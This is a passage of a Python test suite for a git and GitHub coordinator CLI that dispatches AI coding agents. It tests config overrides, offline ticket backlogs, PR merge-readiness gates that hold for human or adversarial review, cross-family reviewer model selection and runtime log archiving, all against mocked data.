    def setUp(self) -> None:
        self.cli = load_coord_cli()

    def test_local_config_override_gitignored_and_zero_settle_dry_run(self) -> None:
        with tempfile.TemporaryDirectory() as tmp, mock.patch.dict(os.environ, {}, clear=False):
            os.environ.pop("COORDINATOR_GH_CLI", None)
            os.environ.pop("COORDINATOR_CONFIG_PATH", None)
            os.environ.pop("COORDINATOR_LOCAL_CONFIG_PATH", None)
            root = Path(tmp) / "repo"
            root.mkdir()
            init_git_repo(root, "https://git.enterprise.example/team/service.git")
            (root / "README.md").write_text("# service\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(root), "add", "."], check=True)
            subprocess.run(["git", "-C", str(root), "commit", "-m", "init"], check=True)

            rc = self.cli.main(["init", "--repo", str(root)])
            self.assertEqual(rc, 0)

            coord_dir = root / ".agents" / "coordinator"
            # Committed coordinator.json stays portable
            (coord_dir / "coordinator.json").write_text(
                json.dumps(
                    {
                        "gh_cli": "gh",
                        "default_reviewers": ["alice", "bob"],
                        "settle_seconds": 300,
                    }
                ),
                encoding="utf-8",
            )
            # Machine-local coordinator.local.json overrides gh_cli, reviewers, settle, dry_run
            local_cfg = coord_dir / "coordinator.local.json"
            local_cfg.write_text(
                json.dumps(
                    {
                        "gh_cli": "enterprise-gh",
                        "default_reviewers": [],
                        "settle_seconds": 0,
                        "dry_run": True,
                        "auto_merge": False,
                    }
                ),
                encoding="utf-8",
            )

            # coordinator.local.json MUST be gitignored, while coordinator.json stays trackable
            ig_local = subprocess.run(
                ["git", "-C", str(root), "check-ignore", "-q", str(local_cfg)],
                check=False,
            )
            ig_tracked = subprocess.run(
                ["git", "-C", str(root), "check-ignore", "-q", str(coord_dir / "coordinator.json")],
                check=False,
            )
            self.assertEqual(ig_local.returncode, 0)
            self.assertNotEqual(ig_tracked.returncode, 0)

            buf = io.StringIO()
            with redirect_stdout(buf):
                self.assertEqual(self.cli.main(["--repo-dir", str(root), "info", "--json"]), 0)
            info = json.loads(buf.getvalue())
            self.assertEqual(info["gh_cli"], "enterprise-gh")
            self.assertEqual(info["default_reviewers"], [])
            self.assertEqual(info["settle_seconds"], 0)
            self.assertTrue(info["dry_run"])
            self.assertFalse(info["auto_merge"])
            self.assertEqual(info["local_config_path"], str(local_cfg.resolve()))

            # Verify settle_seconds=0 settles immediately and dry_run holds READY_TO_MERGE
            now_iso = "2026-11-09T02:59:55Z"
            head_oid = subprocess.run(
                ["git", "-C", str(root), "rev-parse", "HEAD"],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()
            fake_prs = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "pageInfo": {"hasNextPage": False, "endCursor": None},
                            "nodes": [
                                {
                                    "number": 11,
                                    "title": "Add endpoint (#1)",
                                    "body": "Closes #1",
                                    "url": "https://git.enterprise.example/team/service/pull/11",
                                    "isDraft": False,
                                    "mergeStateStatus": "CLEAN",
                                    "reviewDecision": "APPROVED",
                                    "baseRefName": "main",
                                    "headRefName": "feat/1-endpoint",
                                    "headRefOid": head_oid,
                                    "author": {"login": "dev"},
                                    "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                                    "closingIssuesReferences": {
                                        "pageInfo": {"hasNextPage": False},
                                        "nodes": [
                                            {
                                                "number": 1,
                                                "labels": {
                                                    "pageInfo": {"hasNextPage": False},
                                                    "nodes": [],
                                                },
                                            }
                                        ],
                                    },
                                    "reviewRequests": {"nodes": []},
                                    "files": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                                    "commits": {
                                        "nodes": [
                                            {
                                                "commit": {
                                                    "oid": head_oid,
                                                    "committedDate": now_iso,
                                                    "statusCheckRollup": {
                                                        "contexts": {
                                                            "nodes": [
                                                                {
                                                                    "__typename": "CheckRun",
                                                                    "name": "ci",
                                                                    "status": "COMPLETED",
                                                                    "conclusion": "SUCCESS",
                                                                    "completedAt": now_iso,
                                                                }
                                                            ]
                                                        }
                                                    },
                                                }
                                            }
                                        ]
                                    },
                                    "reviews": {
                                        "nodes": [
                                            {
                                                "authorAssociation": "COLLABORATOR",
                                                "author": {"login": "alice"},
                                                "state": "APPROVED",
                                                "submittedAt": now_iso,
                                                "body": "LGTM",
                                                "commit": {"oid": head_oid},
                                            }
                                        ]
                                    },
                                    "reviewThreads": {"nodes": []},
                                    "comments": {
                                        "nodes": [
                                            {
                                                "authorAssociation": "OWNER",
                                                "author": {"login": "adv"},
                                                "createdAt": now_iso,
                                                "body": (
                                                    "### Adversarial Review — Round 1 "
                                                    f"(`{head_oid[:7]}`) — LGTM"
                                                ),
                                            }
                                        ]
                                    },
                                }
                            ],
                        }
                    }
                }
            }
            prs_buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", return_value=fake_prs),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(prs_buf),
            ):
                self.assertEqual(self.cli.main(["--repo-dir", str(root), "prs", "--json"]), 0)
            prs_out = json.loads(prs_buf.getvalue())
            self.assertTrue(prs_out[0]["ci_settled_5m"])
            self.assertEqual(prs_out[0]["settle_seconds_remaining"], 0)
            self.assertEqual(prs_out[0]["next_action"], "DRY_RUN_HOLD")

    def test_backlog_falls_back_gracefully_when_project_scope_missing(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir()
            init_git_repo(root)
            self.cli.main(["init", "--repo", str(root)])
            (root / ".agents" / "coordinator" / "coordinator.json").write_text(
                json.dumps({"project_id": "PVT_kwDOAA1"}),
                encoding="utf-8",
            )

            def fake_gql(query: str, **kwargs):
                if "ProjectV2" in query:
                    raise RuntimeError(
                        'GraphQL failed: [{"type":"INSUFFICIENT_SCOPES","message":"read:project"}]'
                    )
                if "pullRequests(" in query:
                    return {"data": {"repository": {"pullRequests": {"nodes": []}}}}
                return {
                    "data": {
                        "repository": {
                            "issues": {
                                "pageInfo": {"hasNextPage": False, "endCursor": None},
                                "nodes": [
                                    {
                                        "id": "I_1",
                                        "number": 1,
                                        "title": "Add healthcheck",
                                        "body": "Simple slice.",
                                        "milestone": None,
                                        "assignees": {"nodes": []},
                                        "labels": {"nodes": []},
                                        "parent": None,
                                        "blockedBy": {"nodes": []},
                                    }
                                ],
                            }
                        }
                    }
                }

            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(buf),
            ):
                rc = self.cli.main(["--repo-dir", str(root), "backlog", "--json"])
            self.assertEqual(rc, 0)
            out = json.loads(buf.getvalue())
            self.assertEqual([i["number"] for i in out["dispatchable_ready"]], [1])
            self.assertIn("INSUFFICIENT_SCOPES", out.get("board_warning") or "")

    def test_local_markdown_tickets_backlog_and_ticket_subcommand_offline(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir()
            init_git_repo(root)
            (root / "src").mkdir()
            (root / "src" / "schema.py").write_text("v = 1\n", encoding="utf-8")
            (root / ".agents" / "coordinator").mkdir(parents=True)
            (root / ".agents" / "coordinator" / "review-pitfalls.md").write_text(
                "## General\n- Keep deterministic.\n\n"
                "## Area Rules\n- [area:api] Validate payloads.\n",
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(root), "add", "."], check=True)
            subprocess.run(["git", "-C", str(root), "commit", "-m", "init"], check=True)
            self.cli.main(["init", "--repo", str(root)])

            tickets_dir = root / ".agents" / "coordinator" / "tickets"
            tickets_dir.mkdir(parents=True)
            (tickets_dir / "01-schema.md").write_text(
                "# 01: Create schema table\n\n"
                "**Status:** in-progress\n"
                "**Labels:** area:db\n"
                "**Blocked by:** None (can start immediately)\n\n"
                "- [ ] AC1: Create table\n",
                encoding="utf-8",
            )
            (tickets_dir / "02-api-route.md").write_text(
                "# 02: Expose API route\n\n"
                "**Status:** ready-for-agent\n"
                "**Labels:** area:api\n"
                "**Blocked by:** #1\n\n"
                "Reads `src/schema.py` and adds handler.\n"
                "- [ ] AC1: Return 200 JSON\n",
                encoding="utf-8",
            )
            (tickets_dir / "03-done-slice.md").write_text(
                "# 03: Bootstrap config\n\n**Status:** done\n",
                encoding="utf-8",
            )
            (tickets_dir / "04-unblocked-leaf.md").write_text(
                "# 04: Add CLI flag\n\n"
                "**Status:** ready-for-agent\n"
                "**Blocked by:** #3\n\n"
                "- [ ] AC1: Parse `--verbose`\n",
                encoding="utf-8",
            )

            # Active worktree for #1 editing src/schema.py locks that path offline
            wt_dir = Path(tmp) / "wt-1"
            subprocess.run(
                [
                    "git",
                    "-C",
                    str(root),
                    "worktree",
                    "add",
                    "-b",
                    "feat/1-schema",
                    str(wt_dir),
                    "main",
                ],
                check=True,
                capture_output=True,
            )
            (wt_dir / "src" / "schema.py").write_text("v = 2\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(wt_dir), "add", "."], check=True)
            subprocess.run(["git", "-C", str(wt_dir), "commit", "-m", "edit schema"], check=True)

            # Fails if any GitHub CLI call is attempted
            with mock.patch.object(
                self.cli,
                "run_gh_cli",
                side_effect=AssertionError("offline local backlog must not call gh"),
            ):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    rc = self.cli.main(["--repo-dir", str(root), "backlog", "--json"])
                self.assertEqual(rc, 0)
                out = json.loads(buf.getvalue())
                self.assertEqual(out["backlog_source"], "local")
                self.assertEqual([i["number"] for i in out["in_flight_pr"]], [1])
                self.assertEqual([i["number"] for i in out["dispatchable_ready"]], [4])
                self.assertEqual([i["number"] for i in out["soft_ready"]], [2])
                self.assertEqual(
                    out["soft_ready"][0]["mentioned_locked_files"],
                    [{"path": "src/schema.py", "prs": [1]}],
                )

                # Read single ticket + area pitfalls offline, then mark ticket done
                t_buf = io.StringIO()
                with redirect_stdout(t_buf):
                    self.assertEqual(
                        self.cli.main(["--repo-dir", str(root), "ticket", "2", "--json"]), 0
                    )
                t2 = json.loads(t_buf.getvalue())
                self.assertEqual(t2["number"], 2)
                self.assertEqual(t2["title"], "Expose API route")
                self.assertIn("area:api", t2["labels"])

                p_buf = io.StringIO()
                with redirect_stdout(p_buf):
                    self.assertEqual(
                        self.cli.main(
                            ["--repo-dir", str(root), "pitfalls", "--issue", "2", "--json"]
                        ),
                        0,
                    )
                pit = json.loads(p_buf.getvalue())
                self.assertIn("Validate payloads", pit["markdown"])

                done_buf = io.StringIO()
                with redirect_stdout(done_buf):
                    self.assertEqual(
                        self.cli.main(
                            [
                                "--repo-dir",
                                str(root),
                                "ticket",
                                "4",
                                "--set-state",
                                "done",
                                "--json",
                            ]
                        ),
                        0,
                    )
                t4_done = json.loads(done_buf.getvalue())
                self.assertEqual(t4_done["state"], "CLOSED")

                # N1: YAML-frontmatter-only ticket updates frontmatter status without breaking ---
                fm_ticket = tickets_dir / "05-frontmatter-only.md"
                fm_ticket.write_text(
                    "---\n"
                    "number: 5\n"
                    "title: Frontmatter only slice\n"
                    "status: ready-for-agent\n"
                    "---\n\n"
                    "- [ ] AC1: Preserve YAML frontmatter\n",
                    encoding="utf-8",
                )
                fm_buf = io.StringIO()
                with redirect_stdout(fm_buf):
                    self.assertEqual(
                        self.cli.main(
                            [
                                "--repo-dir",
                                str(root),
                                "ticket",
                                "5",
                                "--set-state",
                                "done",
                                "--json",
                            ]
                        ),
                        0,
                    )
                t5_done = json.loads(fm_buf.getvalue())
                self.assertEqual(t5_done["state"], "CLOSED")
                updated_fm_text = fm_ticket.read_text(encoding="utf-8")
                self.assertTrue(updated_fm_text.startswith("---\n"))
                self.assertIn("status: done\n", updated_fm_text)
                self.assertNotIn("**Status:**", updated_fm_text)

    def test_command_backlog_adapter_parses_external_tracker_json(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir()
            init_git_repo(root)
            self.cli.main(["init", "--repo", str(root)])

            stub_script = Path(tmp) / "tracker_export.py"
            stub_script.write_text(
                "import json\n"
                "print(json.dumps([\n"
                '  {"number": 101, "title": "Auth token refresh", "body": "Implement refresh.", '
                '"status": "open", "blocked_by": [], "labels": ["area:auth"], '
                '"url": "https://tracker.example.com/browse/ENG-101"},\n'
                '  {"number": 102, "title": "Session revocation", "body": "Revoke tokens.", '
                '"status": "open", "blocked_by": [101], "labels": ["area:auth"], '
                '"url": "https://tracker.example.com/browse/ENG-102"}\n'
                "]))\n",
                encoding="utf-8",
            )
            (root / ".agents" / "coordinator" / "coordinator.json").write_text(
                json.dumps(
                    {
                        "backlog_source": "command",
                        "backlog_command": [sys.executable, str(stub_script)],
                        "delivery_mode": "local_branch",
                    }
                ),
                encoding="utf-8",
            )

            with mock.patch.object(
                self.cli,
                "run_gh_cli",
                side_effect=AssertionError("command backlog must not call gh"),
            ):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    self.assertEqual(
                        self.cli.main(["--repo-dir", str(root), "backlog", "--json"]), 0
                    )
                out = json.loads(buf.getvalue())
                self.assertEqual(out["backlog_source"], "command")
                self.assertEqual([i["number"] for i in out["dispatchable_ready"]], [101])
                self.assertEqual(
                    out["dispatchable_ready"][0]["url"],
                    "https://tracker.example.com/browse/ENG-101",
                )
                self.assertEqual([i["number"] for i in out["blocked"]], [102])

                t_buf = io.StringIO()
                with redirect_stdout(t_buf):
                    self.assertEqual(
                        self.cli.main(["--repo-dir", str(root), "ticket", "101", "--json"]), 0
                    )
                t101 = json.loads(t_buf.getvalue())
                self.assertEqual(t101["url"], "https://tracker.example.com/browse/ENG-101")

    def test_solo_repo_pr_with_empty_default_reviewers_reaches_ready_to_merge(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir()
            init_git_repo(root)
            (root / "README.md").write_text("# Demo\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(root), "add", "README.md"], check=True)
            subprocess.run(
                ["git", "-C", str(root), "commit", "-m", "init"],
                check=True,
                capture_output=True,
            )
            head_oid = subprocess.run(
                ["git", "-C", str(root), "rev-parse", "HEAD"],
                capture_output=True,
                text=True,
                check=True,
            ).stdout.strip()
            self.cli.main(["init", "--repo", str(root)])
            (root / ".agents" / "coordinator" / "coordinator.json").write_text(
                json.dumps(
                    {
                        "default_reviewers": [],
                        "settle_seconds": 0,
                        "dry_run": False,
                        "auto_merge": True,
                    }
                ),
                encoding="utf-8",
            )

            chk_ok = {
                "__typename": "CheckRun",
                "name": "unit-tests",
                "status": "COMPLETED",
                "conclusion": "SUCCESS",
                "startedAt": "2026-11-09T01:00:00Z",
                "completedAt": "2026-11-09T01:01:00Z",
            }

            def make_pr_node(
                num: int, with_adv_lgtm: bool, review_decision: str | None = None
            ) -> dict:
                comments = (
                    [
                        {
                            "databaseId": 500 + num,
                            "authorAssociation": "OWNER",
                            "author": {"login": "solo-owner"},
                            "createdAt": "2026-11-09T01:02:00Z",
                            "body": (
                                f"### Adversarial Review — Round 1 (`{head_oid[:7]}`) — LGTM\n\n"
                                "All acceptance criteria verified."
                            ),
                        }
                    ]
                    if with_adv_lgtm
                    else []
                )
                return {
                    "number": num,
                    "title": f"feat: slice #{num}",
                    "body": f"Closes #{num}",
                    "url": f"https://github.com/solo-owner/demo-repo/pull/{num}",
                    "isDraft": False,
                    "reviewDecision": review_decision,
                    "mergeStateStatus": "CLEAN",
                    "baseRefName": "main",
                    "headRefName": f"feat/{num}-slice",
                    "headRefOid": head_oid,
                    "author": {"login": "solo-owner"},
                    "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                    "closingIssuesReferences": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                    "assignees": {"nodes": []},
                    "reviewRequests": {"nodes": []},
                    "commits": {
                        "nodes": [
                            {
                                "commit": {
                                    "oid": head_oid,
                                    "committedDate": "2026-11-09T01:00:00Z",
                                    "statusCheckRollup": {
                                        "state": "SUCCESS",
                                        "contexts": {"nodes": [chk_ok]},
                                    },
                                }
                            }
                        ]
                    },
                    "reviewThreads": {"nodes": []},
                    "reviews": {"nodes": []},
                    "comments": {"nodes": comments},
                    "files": {"pageInfo": {"hasNextPage": False}, "nodes": [{"path": "README.md"}]},
                }

            gql_payload = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "nodes": [
                                make_pr_node(32, with_adv_lgtm=True, review_decision=None),
                                make_pr_node(33, with_adv_lgtm=False, review_decision=None),
                                make_pr_node(
                                    34, with_adv_lgtm=True, review_decision="REVIEW_REQUIRED"
                                ),
                            ]
                        }
                    }
                }
            }

            with (
                mock.patch.object(self.cli, "gql", return_value=gql_payload),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
            ):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    self.assertEqual(
                        self.cli.main(["--repo-dir", str(root), "prs", "--no-fetch", "--json"]),
                        0,
                    )
                prs = {p["number"]: p for p in json.loads(buf.getvalue())}
                self.assertEqual(prs[32]["next_action"], "READY_TO_MERGE")
                # Without Gate 4 Adv LGTM, never auto-merge and never ask to assign 0 reviewers
                self.assertEqual(prs[33]["next_action"], "WAITING_HUMAN_REVIEW")
                # Branch protection requiring external approval stays in WAITING_HUMAN_REVIEW
                self.assertEqual(prs[34]["next_action"], "WAITING_HUMAN_REVIEW")

                # Verify team repo with non-empty default_reviewers still requests reviewers
                (root / ".agents" / "coordinator" / "coordinator.json").write_text(
                    json.dumps(
                        {
                            "default_reviewers": ["teammate"],
                            "settle_seconds": 0,
                            "dry_run": False,
                            "auto_merge": True,
                        }
                    ),
                    encoding="utf-8",
                )
                team_buf = io.StringIO()
                with redirect_stdout(team_buf):
                    self.assertEqual(
                        self.cli.main(["--repo-dir", str(root), "prs", "--no-fetch", "--json"]),
                        0,
                    )
                team_prs = {p["number"]: p for p in json.loads(team_buf.getvalue())}
                self.assertEqual(team_prs[32]["next_action"], "NEEDS_REVIEWER_REQUEST")

    def test_nit_backlog_gitignored_in_init_append_nits_and_verify_gate(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir()
            init_git_repo(root)

            # Simulate an older .gitignore missing nit-backlog.md, then upgrade via init
            coord_dir = root / ".agents" / "coordinator"
            coord_dir.mkdir(parents=True, exist_ok=True)
            coord_gitignore = coord_dir / ".gitignore"
            coord_gitignore.write_text("coordinator.local.json\nruntime/\n", encoding="utf-8")

            self.cli.main(["init", "--repo", str(root)])
            self.assertIn("nit-backlog.md", coord_gitignore.read_text(encoding="utf-8"))

            # Reset .gitignore to legacy content to verify append-nits also self-heals .gitignore
            coord_gitignore.write_text("coordinator.local.json\nruntime/\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(root), "add", "."], check=True)
            subprocess.run(
                ["git", "-C", str(root), "commit", "-m", "chore: add coordinator config"],
                check=True,
                capture_output=True,
            )

            nit_buf = io.StringIO()
            with redirect_stdout(nit_buf):
                self.assertEqual(
                    self.cli.main(
                        [
                            "--repo-dir",
                            str(root),
                            "append-nits",
                            "--issue",
                            "28",
                            "--nit",
                            "Extract helper constant",
                            "--json",
                        ]
                    ),
                    0,
                )
            self.assertTrue((coord_dir / "nit-backlog.md").is_file())
            self.assertIn("nit-backlog.md", coord_gitignore.read_text(encoding="utf-8"))

            # Verify verify-gate ignores untracked nit-backlog.md even when not gitignored
            coord_gitignore.write_text("coordinator.local.json\nruntime/\n", encoding="utf-8")
            (coord_dir / "nit-backlog.md").write_text(
                "# Nits\n- [ ] #28: polish\n", encoding="utf-8"
            )
            (root / "src.py").write_text("x = 1\n", encoding="utf-8")
            vg_buf = io.StringIO()
            with redirect_stdout(vg_buf):
                self.assertEqual(
                    self.cli.main(
                        [
                            "--repo-dir",
                            str(root),
                            "verify-gate",
                            "--issue",
                            "28",
                            "--base",
                            "HEAD",
                            "--assigned-files",
                            "src.py",
                            "--skip-command",
                            "--json",
                        ]
                    ),
                    0,
                )
            vg = json.loads(vg_buf.getvalue())
            self.assertTrue(vg["passed"])
            self.assertEqual(vg["assigned_file_drift"], [])

    def test_models_and_spawn_reviewer_cross_family_and_operator_override(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir()
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            self.cli.main(["init", "--repo", str(root)])

            avail_payload = {
                "response": {
                    "models": {
                        "claude-sonnet-high": {
                            "model": "MODEL_PLACEHOLDER_M101",
                            "disabled": False,
                        },
                        "claude-opus-max": {
                            "model": "MODEL_PLACEHOLDER_M102",
                            "disabled": False,
                        },
                        "gemini-pro-high": {
                            "model": "MODEL_PLACEHOLDER_M201",
                            "disabled": False,
                        },
                        "gemini-flash": {
                            "model": "MODEL_PLACEHOLDER_M202",
                            "disabled": False,
                        },
                        "disabled-model": {
                            "model": "MODEL_PLACEHOLDER_M999",
                            "disabled": True,
                        },
                    },
                    "agentModelSorts": [
                        {
                            "groups": [
                                {
                                    "modelIds": [
                                        "gemini-pro-high",
                                        "claude-sonnet-high",
                                        "claude-opus-max",
                                        "gemini-flash",
                                        "disabled-model",
                                    ]
                                }
                            ]
                        }
                    ],
                }
            }

            def make_cascade_payload(claude_frac: float = 0.82, gemini_frac: float = 0.90) -> dict:
                return {
                    "clientModelConfigs": [
                        {
                            "label": "Claude Sonnet 4.5 (High)",
                            "modelOrAlias": {"model": "MODEL_PLACEHOLDER_M101"},
                            "quotaInfo": {"remainingFraction": claude_frac},
                        },
                        {
                            "label": "Claude Opus 4.6 (Max)",
                            "modelOrAlias": {"model": "MODEL_PLACEHOLDER_M102"},
                            "quotaInfo": {"remainingFraction": claude_frac},
                        },
                        {
                            "label": "Gemini 2.5 Pro (High)",
                            "modelOrAlias": {"model": "MODEL_PLACEHOLDER_M201"},
                            "quotaInfo": {"remainingFraction": gemini_frac},
                        },
                        {
                            "label": "Gemini 2.5 Flash",
                            "modelOrAlias": {"model": "MODEL_PLACEHOLDER_M202"},
                            "quotaInfo": {"remainingFraction": 0.98},
                        },
                    ]
                }

            def fake_ls_rpc_normal(method: str, body: dict | None = None) -> dict | None:
                if method == "GetAvailableModels":
                    return avail_payload
                if method == "GetCascadeModelConfigData":
                    return make_cascade_payload(0.82, 0.90)
                return None

            # 1. Default cross_family_review=True: Gemini dev -> picks Claude Sonnet (High over Max)
            buf1 = io.StringIO()
            with (
                mock.patch.object(self.cli, "_call_ls_rpc", side_effect=fake_ls_rpc_normal),
                redirect_stdout(buf1),
            ):
                rc1 = self.cli.main(
                    [
                        "--repo-dir",
                        str(root),
                        "models",
                        "--dev-model",
                        "gemini-pro-high",
                        "--role",
                        "adv-rev",
                        "--json",
                    ]
                )
            self.assertEqual(rc1, 0)
            m1 = json.loads(buf1.getvalue())
            self.assertTrue(m1["cross_family_review"])
            self.assertFalse(m1["override_active"])
            self.assertFalse(m1["quota_fallback"])
            self.assertEqual(m1["dev_family"], "Gemini")
            self.assertEqual(m1["recommended"]["catalog_id"], "claude-sonnet-high")
            self.assertEqual(m1["recommended"]["vendor_family"], "Claude")

            # 2. Low opposite-family quota (<15%) -> auto-fallback to Gemini Pro with warning
            def fake_ls_rpc_low_claude(method: str, body: dict | None = None) -> dict | None:
                if method == "GetAvailableModels":
                    return avail_payload
                if method == "GetCascadeModelConfigData":
                    return make_cascade_payload(0.08, 0.90)
                return None

            buf2 = io.StringIO()
            with (
                mock.patch.object(self.cli, "_call_ls_rpc", side_effect=fake_ls_rpc_low_claude),
                redirect_stdout(buf2),
            ):
                rc2 = self.cli.main(
                    [
                        "--repo-dir",
                        str(root),
                        "models",
                        "--dev-model",
                        "gemini-pro-high",
                        "--role",
                        "adv-rev",
                        "--json",
                    ]
                )
            self.assertEqual(rc2, 0)
            m2 = json.loads(buf2.getvalue())
            self.assertTrue(m2["quota_fallback"])
            self.assertEqual(m2["recommended"]["catalog_id"], "gemini-pro-high")

            # 3. Operator override in coordinator.local.json (cross_family_review=False)
            local_cfg = root / ".agents" / "coordinator" / "coordinator.local.json"
            local_cfg.write_text(json.dumps({"cross_family_review": False}), encoding="utf-8")

            buf3 = io.StringIO()
            with (
                mock.patch.object(self.cli, "_call_ls_rpc", side_effect=fake_ls_rpc_normal),
                redirect_stdout(buf3),
            ):
                rc3 = self.cli.main(
                    [
                        "--repo-dir",
                        str(root),
                        "models",
                        "--dev-model",
                        "gemini-pro-high",
                        "--role",
                        "adv-rev",
                        "--json",
                    ]
                )
            self.assertEqual(rc3, 0)
            m3 = json.loads(buf3.getvalue())
            self.assertFalse(m3["cross_family_review"])
            self.assertTrue(m3["override_active"])
            # Gemini has 90% vs Claude 82%, so override picks highest-quota frontier (Gemini)
            self.assertEqual(m3["recommended"]["catalog_id"], "gemini-pro-high")

            # Re-enable cross_family_review and test register-worker + spawn-reviewer via agentapi
            local_cfg.write_text(json.dumps({"cross_family_review": True}), encoding="utf-8")
            reg_buf = io.StringIO()
            with redirect_stdout(reg_buf):
                self.assertEqual(
                    self.cli.main(
                        [
                            "--repo-dir",
                            str(root),
                            "register-worker",
                            "--name",
                            "dev-31",
                            "--model",
                            "gemini-pro-high",
                            "--role",
                            "dev",
                            "--state",
                            "waiting",
                            "--json",
                        ]
                    ),
                    0,
                )

            agentapi_calls: list[list[str]] = []

            def fake_run_agentapi(cmd_args: list[str]) -> subprocess.CompletedProcess[str]:
                agentapi_calls.append(cmd_args)
                stdout = "ERROR: logging before init\n" + json.dumps(
                    {
                        "response": {
                            "newConversation": {
                                "conversationId": "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee",
                                "prompt": cmd_args[-1],
                            }
                        }
                    }
                )
                return subprocess.CompletedProcess(cmd_args, 0, stdout=stdout, stderr="")

            spawn_buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "_call_ls_rpc", side_effect=fake_ls_rpc_normal),
                mock.patch.object(
                    self.cli, "_resolve_agentapi_bin", return_value="/usr/bin/agentapi"
                ),
                mock.patch.object(self.cli, "_exec_agentapi", side_effect=fake_run_agentapi),
                redirect_stdout(spawn_buf),
            ):
                rc_spawn = self.cli.main(
                    [
                        "--repo-dir",
                        str(root),
                        "spawn-reviewer",
                        "--issue",
                        "31",
                        "--pr",
                        "35",
                        "--role",
                        "adv-rev",
                        "--prompt",
                        "Audit PR #35 against AC1..AC3.",
                        "--coordinator-conv",
                        "11111111-2222-3333-4444-555555555555",
                        "--json",
                    ]
                )
            self.assertEqual(rc_spawn, 0)
            sp = json.loads(spawn_buf.getvalue())
            self.assertTrue(sp["dispatched"])
            self.assertEqual(sp["worker_name"], "adv-rev-31")
            self.assertEqual(sp["selected_model"], "claude-sonnet-high")
            self.assertEqual(sp["conversation_id"], "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee")
            self.assertEqual(len(agentapi_calls), 1)
            self.assertIn("--model=claude-sonnet-high", agentapi_calls[0])
            self.assertIn("send-message", agentapi_calls[0][-1])
            self.assertIn("11111111-2222-3333-4444-555555555555", agentapi_calls[0][-1])

            members_path = root / ".agents" / "coordinator" / "runtime" / "members.json"
            members = json.loads(members_path.read_text(encoding="utf-8"))["members"]
            self.assertEqual(members["dev-31"]["model"], "gemini-pro-high")
            self.assertEqual(members["adv-rev-31"]["model"], "claude-sonnet-high")
            self.assertEqual(
                members["adv-rev-31"]["conversation_id"],
                "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee",
            )

    def test_runtime_archive_compacts_merged_tickets_older_than_retention(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp) / "repo"
            root.mkdir()
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            self.cli.main(["init", "--repo", str(root), "--local-tickets"])

            runtime_dir = root / ".agents" / "coordinator" / "runtime"
            runtime_dir.mkdir(parents=True, exist_ok=True)
            tr_path = runtime_dir / "transitions.jsonl"
            bd_path = runtime_dir / "board.jsonl"

            # Issue #10 merged 30 hours ago -> should move to archive.jsonl
            # Issue #11 merged 2 hours ago -> should stay in active runtime files
            # Issue #12 still in DRAFT_PR_OPEN -> should stay in active runtime files
            tr_rows = [
                {
                    "seq": 1,
                    "ts": "2026-11-07T00:00:00Z",
                    "issue": 10,
                    "pr": 100,
                    "event": "MERGED",
                    "head_oid": "1111111",
                    "agent": "pr-mgr",
                    "reason": "Merged #100",
                },
                {
                    "seq": 2,
                    "ts": "2026-11-08T10:00:00Z",
                    "issue": 12,
                    "pr": 102,
                    "event": "DRAFT_PR_OPEN",
                    "head_oid": "2222222",
                    "agent": "dev-12",
                    "reason": "Draft open",
                },
            ]
            tr_path.write_text(
                "".join(json.dumps(r) + "\n" for r in tr_rows),
                encoding="utf-8",
            )
            bd_rows = [
                {
                    "seq": 1,
                    "time": "2026-11-07 00:00:00 UTC",
                    "agent": "pr-mgr",
                    "kind": "post",
                    "channel": "main",
                    "issue": 10,
                    "mentions": ["coordinator"],
                    "text": "[#10] MERGED PR #100",
                },
                {
                    "seq": 2,
                    "time": "2026-11-08 10:00:00 UTC",
                    "agent": "dev-12",
                    "kind": "post",
                    "channel": "main",
                    "issue": 12,
                    "mentions": ["coordinator"],
                    "text": "[#12] DRAFT_PR_OPEN PR #102",
                },
            ]
            bd_path.write_text(
                "".join(json.dumps(r) + "\n" for r in bd_rows),
                encoding="utf-8",
            )

            fixed_now = self.cli.parse_iso_timestamp("2026-11-08T12:00:00Z")
            assert fixed_now is not None
            tr_buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "_utc_now", return_value=fixed_now),
                redirect_stdout(tr_buf),
            ):
                rc = self.cli.main(
                    [
                        "--repo-dir",
                        str(root),
                        "transition",
                        "--issue",
                        "11",
                        "--pr",
                        "101",
                        "--event",
                        "MERGED",
                        "--post",
                        "--json",
                    ]
                )
            self.assertEqual(rc, 0)

            remaining_tr = [
                json.loads(ln)
                for ln in tr_path.read_text(encoding="utf-8").splitlines()
                if ln.strip()
            ]
